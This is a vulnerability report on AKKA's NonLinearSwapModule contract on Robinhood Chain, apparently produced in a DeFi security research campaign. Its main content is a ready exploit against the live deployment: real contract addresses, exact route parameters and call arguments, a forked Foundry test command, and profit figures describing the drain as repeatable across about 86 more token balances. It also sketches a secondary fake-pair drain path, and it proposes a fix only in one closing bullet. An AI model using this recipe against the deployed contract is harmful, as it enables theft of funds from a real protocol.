# AKKA — public `NonLinearSwapModule.executeNonLinearSwap` spends module-held tokens (Robinhood Chain)

**Protocol:** AKKA (DEX Aggregator, `aggregators` track)  
**Chain:** Robinhood Chain (chainId `4663`)  
**Status:** EXTRACTABLE — unprivileged native-ETH extraction from the deployed module

## Addresses

| Role | Address |
|---|---|
| AKKA Router (Robinhood) | `0x0B00004Ccc39408Fa289e9F6853BFE4eac3E52c8` |
| `router.nonLinearSwapModule()` | `0xAE3FBA9dbc5226A23e4E95EE2C729143d3dB5c6e` |
| `NonLinearSwapModule` (source verified on Robinhood Blockscout) | `0xAE3FBA9dbc5226A23e4E95EE2C729143d3dB5c6e` |
| Uniswap V4 `PoolManager` used by the module | `0x8366a39CC670B4001A1121B8F6A443A643e40951` |
| Module-held airdropped token | `0xeC90adc7157d68d9213a88627b66956950374a3e` (`USDG`, 18 decimals) |
| Robinhood WETH sentinel used by the route | `0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73` |

Pinned state block: **145424276**. At this block the module held
`80,000,000,000,000,000,000,000,000,000` (`8e28` raw) of `0xeC90adc7...` and
`0` native ETH. The Uniswap V4 pool `0xce335d21578d52dccee3f55882ee79029ff089e7735dbdebdc0bdb0eb9d9e2fb`
has `currency0 = address(0)` (native ETH), `currency1 = 0xeC90...`, `fee = 900000`,
`tickSpacing = 9000`, `hooks = address(0)` (read from the PoolManager `Initialize`
log at block `0x4588909`, tx `0x52d7d3e345cbc08dbafd031b73d5396dee717463722344ebe876981fa568d513`).

## Bug

`NonLinearSwapModule.executeNonLinearSwap(uint256,uint256,NonLinearRoute,address,uint256,address)`
is `external` and **has no access control**: it does not check that the caller is the
AKKA Router. Its route payout path (`_singleStep` / `_runRoute`) spends the module's
own token balance (`_spendable`/`_pay` using `TransferHelper` from `address(this)`) and
pays the configured `to` address. The module is intended to be transiently funded by
the Router immediately before the call, but airdropped / stray tokens held by the
module can be spent by **any caller**.

On Robinhood Chain the module held a large airdropped balance of `0xeC90...`. A public
caller can route it through the module's inline Uniswap V4 path (`liquidityType = 24`)
with `to = attacker` and `isToNative = 1`; the PoolManager sends the native ETH output
directly to the caller's `to` address. No approval, signature, keeper role, or capital
is required—the one-step fast path reads `data.srcAmount` and transfers the module's
own balance.

This is the deployed **stage-1 gas build** of `NonLinearSwapModule` (the same older
module family deployed on HyperEVM/XDC/Elysium; source verified at
`robinhoodchain.blockscout.com/address/0xAE3F.../code`).

## Path

1. Snapshot/pin block `145424276`.
2. Build a one-step `NonLinearRoute`:
   - `srcAmount = 8e28` (module balance, or current `IERC20(token).balanceOf(module)`)
   - `dstMinAmount = 0`, `isFromNative = 0`, `isToNative = 1`
   - one `NonLinearRouteStep`:
     - `srcToken = 0xeC90adc7157d68d9213a88627b66956950374a3e`
     - `dstToken = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73` (WETH; mapped to currency0=0 by `_v4Shape`)
     - `pairAddr = 0x8366a39CC670B4001A1121B8F6A443A643e40951` (module's immutable PoolManager)
     - `percentage = 1_000_000`, `fee = 900_000`, `feeSrc = 10_000`, `feeDst = 10_000`
     - `liquidityType = 24`
     - `data = abi.encode(int24(9000), address(0), address(0), token)`
3. Call `executeNonLinearSwap(0, 0, route, attacker, type(uint256).max, address(0))` from
   an unprivileged EOA/contract.
4. `_singleStep` sees one untaxed step on the inline V4 path, calls `_swapUniV4`,
   syncs/settles `token`, swaps `currency1 -> currency0` through the V4 pool, and
   `unlockCallback` executes `manager.take(address(0), attacker, amountOut)` — native
   ETH is sent to `attacker`. `amountOut = 34,711,027,855,276` wei was returned.

The same missing caller check also lets any caller spend any other token that reaches
the module: with `liquidityType = 0` and an attacker-controlled `pairAddr`, the inline
V2 path transfers the module's full `data.srcAmount` balance to the fake pair before
computing a fake output; `amountOutMin = 0` lets the route complete. That is a
secondary path for tokens without a known V4 pool key. The V4 path above is proven
end-to-end on the fork and does not require deploying any attacker code.

## State delta (pinned block 145424276)

- Before: module balance `0xeC90...` = `80,000,000,000,000,000,000,000,000,000`;
  module native ETH = `0`; attacker EOA native ETH = baseline.
- After the one call:
  - module balance `0xeC90...` = `0` (full `8e28` spent)
  - PoolManager receives/consumes the tokens; V4 pool reserves change
  - attacker native ETH increases by `34,711,027,855,276` wei (`0.000034711027855276 ETH`)
- The module also holds ~86 non-dust airdropped token balances on Robinhood at this
  block (e.g. `0x0EF3...` 37e18, `0xA1e8...` 5e18, `0xEF16...` 50000e18); the same
  public entrypoint can spend them via inline V2/V4 routes. The single top-token
  proof is sufficient for a positive-net extraction.

## Economics

At the pinned block, the V4 pool has a 90% fee (`fee=900000`), so one call yields
**34,711,027,855,276 wei = 0.000034711 ETH**. Using ETH ≈ `$1,529` (WETH exchange rate
on Base at the same snapshot; Robinhood native ETH is the gas/asset token), gross
proceeds are **≈ $0.0531**.

The Foundry fork call used **138,769 gas**. Robinhood Chain gas price at the block is
`20,000,000 wei` (0.02 gwei): `138,769 × 20,000,000 = 2.775e12 wei = 0.000002775 ETH
≈ $0.00424`. No flashloan, no capital, no bridging is needed (the output is already
native ETH on Robinhood Chain). Net **≈ $0.0489 per top-token call**, before any of
the other ~86 module-held tokens. This is small in absolute terms but strictly
net-positive, deterministic, and repeatable across the module's non-dust balances.
A real EOA transaction adds 21,000 intrinsic gas plus calldata, still < $0.006 total.

## PoC

- Harness: `waves/wave_29/work/akka/fuzz/test/RobinhoodModuleDrain.t.sol`
- Run:
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_29/work/akka/fuzz
  forge test --fork-url https://rpc.mainnet.chain.robinhood.com \
    --fork-block-number 145424276 --match-test test_drain_module_eth -vvvv
  ```
- Result: `[PASS] test_drain_module_eth()` — `out: 34711027855276`, `eth: 34711027855276` (gas `138769`).

## Risks / caveats

- Snapshot-specific airdropped token balances and V4 pool fee/liquidity can change;
  re-read balances, `Initialize` pool key and current block before repeating.
- The V4 pool's 90% fee makes output smaller than the nominal DexScreener price; the
  exact on-chain trace is the authoritative `34,711,027,855,276` wei.
- The module's public V2 fake-pair path drains any other token held there, but
  turning those tokens into ETH requires selling them on a DEX (small, shallow pools).
- Fix: gate every module entrypoint on `msg.sender == nonLinearSwapModule`/router (or
  ensure all externally callable swap entries reject calls not initiated by the
  router), and sweep airdropped/stray balances only through an owner-gated sweep to a
  fixed recovery address.
